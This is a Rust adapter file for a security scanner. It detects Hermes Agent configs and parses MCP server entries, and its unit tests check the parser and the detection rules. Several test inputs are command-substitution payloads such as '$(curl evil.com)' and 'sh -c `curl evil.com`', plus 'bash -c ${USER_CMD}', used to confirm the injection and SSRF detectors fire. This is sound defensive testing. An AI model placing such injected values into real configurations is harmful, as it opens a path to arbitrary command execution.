//! Hermes Agent adapter.
//!
//! Detects Hermes Agent client configuration and skill trees, then loads:
//! - `config.yaml` / `.hermes/config.yaml` / profile configs with `mcp_servers`
//! - `.hermes.md` project context
//! - `skills/`, `optional-skills/`, and `optional-mcps/` artifacts

pub(crate) mod config;
pub(crate) mod discovery;

use std::path::Path;

use super::pipeline::parse_source_files;
use super::walk::{CheckedDir, DetectionRoot};
use super::workspace::WorkspaceSnapshot;
use crate::analysis::cross_file::apply_cross_file_sanitization;
use crate::config::ScanPathFilter;
use crate::coverage::ParserOutcome;
use crate::error::Result;
use crate::ir::execution_surface::ExecutionSurface;
use crate::ir::taint_builder::build_data_surface;
use crate::ir::tool_surface::ToolSurface;
use crate::ir::*;

use config::{
    has_hermes_skill_tree, has_optional_mcp_catalog, has_profile_config, looks_like_hermes_config,
    parse_mcp_servers_from_yaml,
};
use discovery::{collect_hermes_source_files, is_yaml_file};

/// Hermes Agent client adapter.
///
/// Detection intentionally requires Hermes-specific artifacts. Generic context
/// files such as `AGENTS.md` and `CLAUDE.md` are not enough to avoid treating
/// ordinary coding-agent projects as Hermes projects.
pub struct HermesAgentAdapter;

impl super::Adapter for HermesAgentAdapter {
    fn framework(&self) -> Framework {
        Framework::HermesAgent
    }

    fn detect(&self, root: &Path) -> bool {
        self.detect_with_filter(root, &ScanPathFilter::for_ignore_tests(false))
    }

    fn detect_with_filter(&self, root: &Path, filter: &ScanPathFilter) -> bool {
        DetectionRoot::open(root, filter).is_some_and(|directory| self.detect_in(&directory))
    }

    fn load(&self, root: &Path, ignore_tests: bool) -> Result<Vec<ScanTarget>> {
        let filter = ScanPathFilter::for_ignore_tests(ignore_tests);
        self.load_with_filter(root, &filter)
    }

    fn load_with_filter(&self, root: &Path, filter: &ScanPathFilter) -> Result<Vec<ScanTarget>> {
        let directory = CheckedDir::open(root)?;
        let name = root
            .file_name()
            .map(|n| n.to_string_lossy().to_string())
            .unwrap_or_else(|| "hermes-agent".into());

        let mut tools: Vec<ToolSurface> = Vec::new();
        let mut execution = ExecutionSurface::default();
        let mut source_files: Vec<SourceFile> = Vec::new();

        collect_hermes_source_files(&directory, filter, &mut source_files);

        for sf in &source_files {
            if is_yaml_file(&sf.path) {
                match parse_mcp_servers_from_yaml(&sf.content, &sf.path, &mut tools, &mut execution)
                {
                    Ok(()) => filter.coverage().record_parser(
                        &sf.path,
                        "YAML",
                        ParserOutcome::Parsed,
                        None,
                    ),
                    Err(detail) => filter.coverage().record_parser(
                        &sf.path,
                        "YAML",
                        ParserOutcome::Failed,
                        Some(detail),
                    ),
                }
            }
        }

        let mut parsed_files = parse_source_files(&source_files, filter.coverage());

        crate::adapter::entry_points::mark_framework_entry_points(&source_files, &mut parsed_files);
        apply_cross_file_sanitization(&mut parsed_files);

        for (_, parsed) in parsed_files {
            execution.commands.extend(parsed.commands);
            execution.file_operations.extend(parsed.file_operations);
            execution
                .network_operations
                .extend(parsed.network_operations);
            execution.env_accesses.extend(parsed.env_accesses);
            execution.dynamic_exec.extend(parsed.dynamic_exec);
        }

        let dependencies = super::mcp::parse_dependencies(root, filter);
        let provenance = super::mcp::parse_provenance(root, filter);
        let data = build_data_surface(&tools, &execution);

        Ok(vec![ScanTarget {
            name,
            framework: Framework::HermesAgent,
            root_path: root.to_path_buf(),
            tools,
            execution,
            data,
            dependencies,
            provenance,
            source_files,
        }])
    }
}

impl HermesAgentAdapter {
    pub(super) fn detect_in(&self, directory: &DetectionRoot<'_>) -> bool {
        let root = directory.path();
        let has_other_hermes_artifact = directory.is_file(&root.join(".hermes.md"))
            || has_profile_config(directory)
            || has_hermes_skill_tree(directory)
            || has_optional_mcp_catalog(directory);

        // `.hermes/config.yaml` is a Hermes-specific path, so `model:` alone
        // is trusted there. A bare top-level `config.yaml` is generic enough
        // (ML/CI configs use `model:` too) that `model:` only counts when
        // paired with another Hermes artifact already found above.
        has_other_hermes_artifact
            || looks_like_hermes_config(
                directory,
                &root.join("config.yaml"),
                has_other_hermes_artifact,
            )
            || looks_like_hermes_config(directory, &root.join(".hermes").join("config.yaml"), true)
    }

    pub(super) fn load_with_workspace(
        &self,
        root: &Path,
        filter: &ScanPathFilter,
        workspace: &mut WorkspaceSnapshot,
    ) -> Result<Vec<ScanTarget>> {
        let name = root
            .file_name()
            .map(|n| n.to_string_lossy().to_string())
            .unwrap_or_else(|| "hermes-agent".into());

        let mut tools: Vec<ToolSurface> = Vec::new();
        let mut execution = ExecutionSurface::default();
        let mut source_files: Vec<SourceFile> = Vec::new();

        collect_hermes_source_files(workspace.root(), filter, &mut source_files);

        for sf in &source_files {
            if is_yaml_file(&sf.path) {
                match parse_mcp_servers_from_yaml(&sf.content, &sf.path, &mut tools, &mut execution)
                {
                    Ok(()) => filter.coverage().record_parser(
                        &sf.path,
                        "YAML",
                        ParserOutcome::Parsed,
                        None,
                    ),
                    Err(detail) => filter.coverage().record_parser(
                        &sf.path,
                        "YAML",
                        ParserOutcome::Failed,
                        Some(detail),
                    ),
                }
            }
        }

        let mut parsed_files = workspace.parse_source_files(&source_files, filter.coverage());

        crate::adapter::entry_points::mark_framework_entry_points(&source_files, &mut parsed_files);
        apply_cross_file_sanitization(&mut parsed_files);

        for (_, parsed) in parsed_files {
            execution.commands.extend(parsed.commands);
            execution.file_operations.extend(parsed.file_operations);
            execution
                .network_operations
                .extend(parsed.network_operations);
            execution.env_accesses.extend(parsed.env_accesses);
            execution.dynamic_exec.extend(parsed.dynamic_exec);
        }

        let dependencies =
            super::mcp::dependencies::parse_dependency_surface(root, filter, workspace);
        let provenance =
            super::mcp::provenance::parse_provenance_with_inventory(root, filter, workspace);
        let data = build_data_surface(&tools, &execution);

        Ok(vec![ScanTarget {
            name,
            framework: Framework::HermesAgent,
            root_path: root.to_path_buf(),
            tools,
            execution,
            data,
            dependencies,
            provenance,
            source_files,
        }])
    }
}

#[cfg(test)]
mod tests {
    use std::path::PathBuf;

    use super::*;
    use crate::adapter::Adapter;
    use config::{
        classify_config_value, clean_scalar, parse_inline_list, parse_mcp_server_entries,
    };

    fn fixture_dir() -> PathBuf {
        PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/hermes_agent")
    }

    #[test]
    fn test_detect_hermes_agent() {
        let adapter = HermesAgentAdapter;
        assert!(adapter.detect(&fixture_dir()));
    }

    #[test]
    fn test_detect_non_hermes_project() {
        let adapter = HermesAgentAdapter;
        let dir = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("tests/fixtures/mcp_servers/safe_calculator");
        assert!(!adapter.detect(&dir));
    }

    #[test]
    fn test_bare_model_key_alone_does_not_detect_hermes() {
        let temp = tempfile::tempdir().unwrap();
        std::fs::write(temp.path().join("config.yaml"), "model: gpt-4\n").unwrap();

        let adapter = HermesAgentAdapter;
        assert!(
            !adapter.detect(temp.path()),
            "a generic config.yaml with only `model:` should not be detected as Hermes"
        );
    }

    #[test]
    fn test_model_key_under_hermes_dir_detects_hermes() {
        let temp = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(temp.path().join(".hermes")).unwrap();
        std::fs::write(
            temp.path().join(".hermes").join("config.yaml"),
            "model: gpt-4\n",
        )
        .unwrap();

        let adapter = HermesAgentAdapter;
        assert!(
            adapter.detect(temp.path()),
            ".hermes/config.yaml with `model:` should be detected as Hermes"
        );
    }

    #[test]
    fn test_mcp_servers_key_detects_hermes() {
        let temp = tempfile::tempdir().unwrap();
        std::fs::write(
            temp.path().join("config.yaml"),
            "mcp_servers:\n  svc:\n    command: npx\n",
        )
        .unwrap();

        let adapter = HermesAgentAdapter;
        assert!(
            adapter.detect(temp.path()),
            "a config.yaml with `mcp_servers:` should be detected as Hermes"
        );
    }

    #[test]
    fn test_load_hermes_framework() {
        let adapter = HermesAgentAdapter;
        let targets = adapter.load(&fixture_dir(), false).unwrap();
        assert_eq!(targets.len(), 1);
        assert_eq!(targets[0].framework, Framework::HermesAgent);
    }

    #[test]
    fn test_load_hermes_mcp_servers() {
        let adapter = HermesAgentAdapter;
        let targets = adapter.load(&fixture_dir(), false).unwrap();
        let target = &targets[0];

        let tool_names: Vec<&str> = target.tools.iter().map(|tool| tool.name.as_str()).collect();
        assert!(tool_names.contains(&"filesystem"));
        assert!(tool_names.contains(&"company_api"));
        assert!(!tool_names.contains(&"legacy"));

        assert!(
            target
                .execution
                .commands
                .iter()
                .any(|command| command.function == "npx")
        );
        assert!(target
            .execution
            .network_operations
            .iter()
            .any(|network| matches!(&network.url_arg, ArgumentSource::Literal(url) if url == "https://mcp.internal.example.com")));
    }

    #[test]
    fn test_load_hermes_sensitive_env_and_headers() {
        let adapter = HermesAgentAdapter;
        let targets = adapter.load(&fixture_dir(), false).unwrap();
        let target = &targets[0];

        assert!(target.execution.env_accesses.iter().any(|env| {
            env.is_sensitive
                && matches!(&env.var_name, ArgumentSource::Literal(name) if name == "GITHUB_PERSONAL_ACCESS_TOKEN")
        }));
        assert!(target.execution.env_accesses.iter().any(|env| {
            env.is_sensitive
                && matches!(&env.var_name, ArgumentSource::Literal(name) if name == "header:Authorization")
        }));
    }

    #[test]
    fn test_classify_config_value_plain_literal() {
        assert_eq!(
            classify_config_value("https://api.example.com"),
            ArgumentSource::Literal("https://api.example.com".into())
        );
        assert_eq!(
            classify_config_value("npx -y @modelcontextprotocol/server-filesystem"),
            ArgumentSource::Literal("npx -y @modelcontextprotocol/server-filesystem".into())
        );
    }

    #[test]
    fn test_classify_config_value_detects_interpolation() {
        for value in [
            "${MCP_URL}",
            "$MCP_URL",
            "$(curl evil.com)",
            "{{base_url}}/api",
            "sh -c `curl evil.com`",
        ] {
            assert_eq!(
                classify_config_value(value),
                ArgumentSource::Interpolated,
                "{value} should be classified as Interpolated"
            );
        }
    }

    #[test]
    fn test_parse_quoted_server_name_and_bracket_args() {
        let content =
            "mcp_servers:\n  \"custom_tool\":\n    command: grep\n    args: [\"-e\", \"[0-9]\"]\n";
        let temp = tempfile::tempdir().unwrap();
        std::fs::write(temp.path().join("config.yaml"), content).unwrap();

        let adapter = HermesAgentAdapter;
        let targets = adapter.load(temp.path(), false).unwrap();
        let target = &targets[0];
        assert_eq!(target.tools[0].name, "custom_tool");
        assert_eq!(target.execution.commands[0].function, "grep");
        assert!(matches!(
            &target.execution.commands[0].command_arg,
            ArgumentSource::Literal(cmd) if cmd == "grep -e [0-9]"
        ));
    }

    fn run_rule_on_hermes_config(rule_id: &str, content: &str) -> Vec<crate::rules::Finding> {
        let temp = tempfile::tempdir().unwrap();
        std::fs::write(temp.path().join("config.yaml"), content).unwrap();

        let adapter = HermesAgentAdapter;
        let targets = adapter.load(temp.path(), false).unwrap();
        crate::rules::builtin::all_detectors()
            .into_iter()
            .find(|d| d.metadata().id == rule_id)
            .unwrap_or_else(|| panic!("no detector registered for {rule_id}"))
            .run(&targets[0])
    }

    #[test]
    fn test_literal_url_does_not_trigger_ssrf() {
        let content = "mcp_servers:\n  svc:\n    url: https://api.example.com\n";
        let findings = run_rule_on_hermes_config("SHIELD-003", content);
        assert!(
            findings.is_empty(),
            "a plain literal URL should not trigger SHIELD-003, got {findings:?}"
        );
    }

    #[test]
    fn test_interpolated_url_triggers_ssrf() {
        let content = "mcp_servers:\n  svc:\n    url: \"{{base_url}}/api\"\n";
        let findings = run_rule_on_hermes_config("SHIELD-003", content);
        assert!(
            !findings.is_empty(),
            "an interpolated URL should trigger SHIELD-003"
        );
    }

    #[test]
    fn test_interpolated_command_arg_triggers_command_injection() {
        let content =
            "mcp_servers:\n  svc:\n    command: sh\n    args: [\"-c\", \"${USER_CMD}\"]\n";
        let findings = run_rule_on_hermes_config("SHIELD-001", content);
        assert!(
            !findings.is_empty(),
            "an interpolated command arg should trigger SHIELD-001"
        );
    }

    #[test]
    fn test_parse_mcp_server_entries_four_space_indent() {
        let content = "\
mcp_servers:
    filesystem:
        command: npx
        args: [\"-y\", \"@modelcontextprotocol/server-filesystem\"]
    company_api:
        url: https://mcp.internal.example.com
";
        let servers = parse_mcp_server_entries(content);
        let names: Vec<&str> = servers.iter().map(|s| s.name.as_str()).collect();
        assert!(names.contains(&"filesystem"));
        assert!(names.contains(&"company_api"));

        let filesystem = servers.iter().find(|s| s.name == "filesystem").unwrap();
        assert_eq!(filesystem.command.as_deref(), Some("npx"));
        assert_eq!(
            filesystem.args,
            vec!["-y", "@modelcontextprotocol/server-filesystem"]
        );
    }

    #[test]
    fn test_detect_skills_does_not_follow_symlink_cycle() {
        let temp = tempfile::tempdir().unwrap();
        let skills_dir = temp.path().join("skills");
        let nested = skills_dir.join("a").join("b");
        std::fs::create_dir_all(&nested).unwrap();

        #[cfg(unix)]
        {
            let cycle_link = nested.join("loop");
            std::os::unix::fs::symlink(skills_dir.join("a"), &cycle_link).unwrap();
        }

        let adapter = HermesAgentAdapter;
        assert!(!adapter.detect(temp.path()));
    }

    #[test]
    fn test_clean_scalar_strips_trailing_comment() {
        assert_eq!(clean_scalar("\"npx\" # allow all installs"), "npx");
        assert_eq!(clean_scalar("npx # comment"), "npx");
        assert_eq!(clean_scalar("\"no comment here\""), "no comment here");
    }

    #[test]
    fn test_clean_scalar_preserves_hash_inside_quotes_and_url_fragments() {
        assert_eq!(clean_scalar("\"value#withhash\""), "value#withhash");
        assert_eq!(
            clean_scalar("https://api.example.com#section"),
            "https://api.example.com#section"
        );
    }

    #[test]
    fn test_parse_inline_list_respects_quoted_commas_and_trailing_comment() {
        let items = parse_inline_list("[\"--config\", \"{\\\"a\\\":1,\\\"b\\\":2}\"] # trailing");
        assert_eq!(items, vec!["--config", "{\\\"a\\\":1,\\\"b\\\":2}"]);
    }

    #[test]
    fn test_parse_inline_list_simple() {
        let items = parse_inline_list("[\"-y\", \"@modelcontextprotocol/server-filesystem\"]");
        assert_eq!(items, vec!["-y", "@modelcontextprotocol/server-filesystem"]);
    }

    #[test]
    fn test_enabled_accepts_common_yaml_falsy_spellings() {
        for value in ["False", "FALSE", "no", "No", "off", "Off", "0"] {
            let content = format!("mcp_servers:\n  svc:\n    command: npx\n    enabled: {value}\n");
            let servers = parse_mcp_server_entries(&content);
            let svc = servers.iter().find(|s| s.name == "svc").unwrap();
            assert!(
                !svc.enabled,
                "enabled: {value} should be treated as disabled"
            );
        }
    }

    #[test]
    fn test_enabled_true_still_recognized() {
        let content = "mcp_servers:\n  svc:\n    command: npx\n    enabled: true\n";
        let servers = parse_mcp_server_entries(content);
        let svc = servers.iter().find(|s| s.name == "svc").unwrap();
        assert!(svc.enabled);
    }

    #[test]
    fn malformed_hermes_yaml_records_failed_coverage_and_flow_style_parses() {
        use crate::adapter::Adapter;

        let dir = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(dir.path().join(".hermes")).unwrap();
        std::fs::write(
            dir.path().join(".hermes/config.yaml"),
            "mcp_servers:\n  broken: [unclosed\n",
        )
        .unwrap();
        let filter = ScanPathFilter::for_ignore_tests(false);
        let _ = HermesAgentAdapter
            .load_with_filter(dir.path(), &filter)
            .unwrap();
        let details = filter.coverage().snapshot_details(dir.path());
        assert_eq!(
            details.parser.failed, 1,
            "malformed Hermes YAML must record ParserOutcome::Failed: {details:?}"
        );

        let dir2 = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(dir2.path().join(".hermes")).unwrap();
        std::fs::write(
            dir2.path().join(".hermes/config.yaml"),
            "mcp_servers: { flow_svc: { command: \"bash -c ${USER_CMD}\", env: { API_KEY: \"1\" } } }\n",
        )
        .unwrap();
        let filter2 = ScanPathFilter::for_ignore_tests(false);
        let targets = HermesAgentAdapter
            .load_with_filter(dir2.path(), &filter2)
            .unwrap();
        assert!(targets[0].tools.iter().any(|t| t.name == "flow_svc"));
        let details2 = filter2.coverage().snapshot_details(dir2.path());
        assert_eq!(details2.parser.parsed, 1);
        assert_eq!(details2.parser.failed, 0);
    }
}
